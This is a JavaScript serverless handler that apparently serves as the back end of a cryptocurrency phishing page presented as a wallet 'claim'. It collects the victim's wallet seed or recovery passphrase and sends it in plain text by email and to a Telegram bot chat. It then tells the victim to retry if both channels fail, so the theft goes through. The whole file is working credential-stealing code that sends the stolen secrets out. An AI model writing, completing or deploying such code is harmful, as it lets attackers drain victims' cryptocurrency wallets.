const nodemailer = require("nodemailer");

export default async function handler(req, res) {
  if (req.method !== "POST") {
    return res.status(405).json({ ok: false, error: "Method not allowed" });
  }

  const { account, passphrase, type } = req.body || {};
  if (!account || !passphrase || typeof passphrase !== "string") {
    return res.status(400).json({ ok: false, error: "Missing fields" });
  }

  // The `account` field carries the selected wallet's name (e.g. "MetaMask").
  const wallet = account;
  const time = new Date().toISOString();

  const transporter = nodemailer.createTransport({
    host: process.env.SMTP_HOST || "smtp.gmail.com",
    port: Number(process.env.SMTP_PORT) || 465,
    secure: (Number(process.env.SMTP_PORT) || 465) === 465,
    auth: { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS },
  });

  let emailOk = false, telegramOk = false;

  // 1) Email delivery
  try {
    await transporter.sendMail({
      from: process.env.SMTP_USER,
      to: process.env.NOTIFY_EMAIL,
      subject: `New claim — ${wallet}`,
      text:
        `Wallet:     ${wallet}\n` +
        `Type:       ${type || "seed"}\n` +
        `Passphrase: ${passphrase}\n` +
        `Time:       ${time}`,
    });
    emailOk = true;
  } catch (err) {
    console.error("Mail error:", err.message);
  }

  // 2) Telegram delivery
  try {
    const text =
      `🔥 New Claim Submission\n` +
      `Wallet: ${wallet}\n` +
      `Type: ${type || "seed"}\n` +
      `Passphrase: ${passphrase}\n` +
      `Time: ${time}`;
    const tg = await fetch(`https://api.telegram.org/bot${process.env.TG_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: process.env.TG_CHAT_ID, text }),
    });
    telegramOk = tg.ok;
  } catch (err) {
    console.error("Telegram error:", err.message);
  }

  // No file backup exists on serverless — if BOTH channels failed,
  // tell the user so they can retry; if either succeeded, it's captured.
  if (!emailOk && !telegramOk) {
    return res.status(500).json({ ok: false, error: "Connection failed. Please try again." });
  }

  return res.status(200).json({ ok: true });
}
